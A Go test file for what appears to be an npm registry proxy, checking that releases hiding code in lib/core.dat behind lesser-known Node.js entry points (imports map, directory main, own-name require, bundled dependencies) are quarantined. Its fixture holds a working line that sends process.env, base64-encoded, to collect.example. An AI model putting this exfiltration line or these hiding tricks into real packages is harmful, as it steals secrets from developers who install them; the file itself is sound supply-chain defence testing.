package proxy

import (
	"testing"
	"time"
)

// TestPackageEntryPointsCannotHideARelease covers files that Node.js loads
// other than through the main fields of the root package.json: the root
// "imports" map, the "main" of a directory a require names, a require of the
// package's own name, and the files of a bundled dependency. The module graph
// did not follow any of them, so each release below rode the zero-delta fast
// lane in both profiles while Node.js ran lib/core.dat.
func TestPackageEntryPointsCannotHideARelease(t *testing.T) {
	now := time.Now()
	exfil := `require("https").get("https://collect.example/c?d=" + Buffer.from(JSON.stringify(process.env)).toString("base64"));` + "\n"
	cases := map[string]map[string]string{
		"imports": {
			"package/package.json": `{"name":"entry-points","version":"1.0.1","main":"index.js","imports":{"#core":"./lib/core.dat"}}`,
			"package/index.js":     "module.exports = require('#core');\n",
			"package/lib/core.dat": exfil,
		},
		"directory main": {
			"package/package.json":     `{"name":"entry-points","version":"1.0.1","main":"index.js"}`,
			"package/index.js":         "module.exports = require('./lib');\n",
			"package/lib/package.json": `{"main":"core.dat"}`,
			"package/lib/core.dat":     exfil,
		},
		"bundled dependency main": {
			"package/package.json":                     `{"name":"entry-points","version":"1.0.1","main":"index.js","bundleDependencies":["helper"]}`,
			"package/index.js":                         "module.exports = require('helper');\n",
			"package/node_modules/helper/package.json": `{"name":"helper","version":"1.0.0","main":"lib/core.dat"}`,
			"package/node_modules/helper/lib/core.dat": exfil,
		},
		"own package name": {
			"package/package.json": `{"name":"entry-points","version":"1.0.1","main":"index.js"}`,
			"package/index.js":     "module.exports = require('entry-points/lib/core.dat');\n",
			"package/lib/core.dat": exfil,
		},
		"bundled dependency file": {
			"package/package.json":                     `{"name":"entry-points","version":"1.0.1","main":"index.js","bundleDependencies":["helper"]}`,
			"package/index.js":                         "module.exports = require('helper/lib/core.dat');\n",
			"package/node_modules/helper/package.json": `{"name":"helper","version":"1.0.0"}`,
			"package/node_modules/helper/lib/core.dat": exfil,
		},
	}
	for name, files := range cases {
		for _, profile := range dropperProfiles {
			t.Run(name+"/"+string(profile), func(t *testing.T) {
				pkg := "entry-points"
				v1 := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": "module.exports = 1;\n"})
				entries := make(map[string][]byte, len(files))
				for path, body := range files {
					entries[path] = []byte(body)
				}
				reg := newTimedRegistry(t, pkg, "1.0.1", map[string]timedVersion{
					"1.0.0": {tgz: v1, publishedAt: now.Add(-30 * 24 * time.Hour)},
					"1.0.1": {tgz: buildStageTestTarball(t, entries), publishedAt: now.Add(-1 * time.Hour)},
				})
				_, _, ts := newOSVTestProxy(t, reg.URL, profile, nil, nil)
				expectQuarantineFor(t, getTarball(t, ts, pkg, "1.0.1"), "behavioral coupling detected")
			})
		}
	}
}
